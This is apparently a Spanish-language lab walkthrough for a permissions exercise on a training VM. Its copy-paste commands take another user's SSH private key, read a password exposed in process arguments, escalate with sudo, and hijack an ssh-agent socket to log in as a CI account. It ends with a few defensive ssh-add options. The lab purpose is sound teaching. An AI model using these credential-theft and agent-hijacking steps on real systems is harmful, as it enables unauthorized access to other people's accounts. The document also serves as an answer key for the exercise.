# A1 - Permisos

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Todo esto necesita la VM levantada (`10.168.192.7`) y las claves en `~/Downloads/`. No hay nada precalculable offline.

---

## 1. SSH Login

```bash
chmod 0600 ~/Downloads/alice_ecdsa
ssh -p 2261 -i ~/Downloads/alice_ecdsa alice@10.168.192.7
```

---

## 2. Private Key Ajena

Buscar dentro de `/home` una clave de otro usuario:

```bash
ssh -p 2261 -i ~/Downloads/alice_ecdsa alice@10.168.192.7
cd /home
ls
cd bob
ls -lah
```

Aparece `bob_ecdsa` en la carpeta de Bob.

```bash
# Opción 1: SSH directo desde la sesión de Alice
ssh -p 2261 -i bob_ecdsa bob@10.168.192.7

# Opción 2: copiarla a Kali primero
scp -P 2261 -i ~/Downloads/alice_ecdsa alice@10.168.192.7:/home/bob/bob_ecdsa .
chmod 0600 bob_ecdsa
ssh -p 2261 -i bob_ecdsa bob@10.168.192.7
```

---

## 3. Hardcoding

```bash
ssh -p 2261 -i ~/Downloads/alice_ecdsa alice@10.168.192.7
ps
```

Buscar un proceso de login con la password de Charlie visible en los argumentos (algo como `/bin/mylogin.sh --user=charlie --password=...`):

```bash
ssh -p 2261 charlie@10.168.192.7
# ingresar la password encontrada en ps
```

---

## 4. Movimiento Lateral

```bash
ssh -p 2261 charlie@10.168.192.7
sudo su - darleen
```

---

## 5. SSH Hijacking

```bash
ssh -p 2261 charlie@10.168.192.7
sudo su darleen          # sin "-", para no limpiar el entorno

ps aux | grep ssh-agent  # confirmar que hay un agente de darleen corriendo
find /tmp -user darleen  # buscar el socket, ej: /tmp/ssh-XXXXXX/agent.NNN

SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.NNN ssh-add -l          # ver qué claves tiene cargadas
SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.NNN ssh -p 2261 ci-builder@10.168.192.7
```

Defensa: `ssh-add -c` (pide confirmación por uso), `-t <segundos>` (expira), `-x` (agente con password).
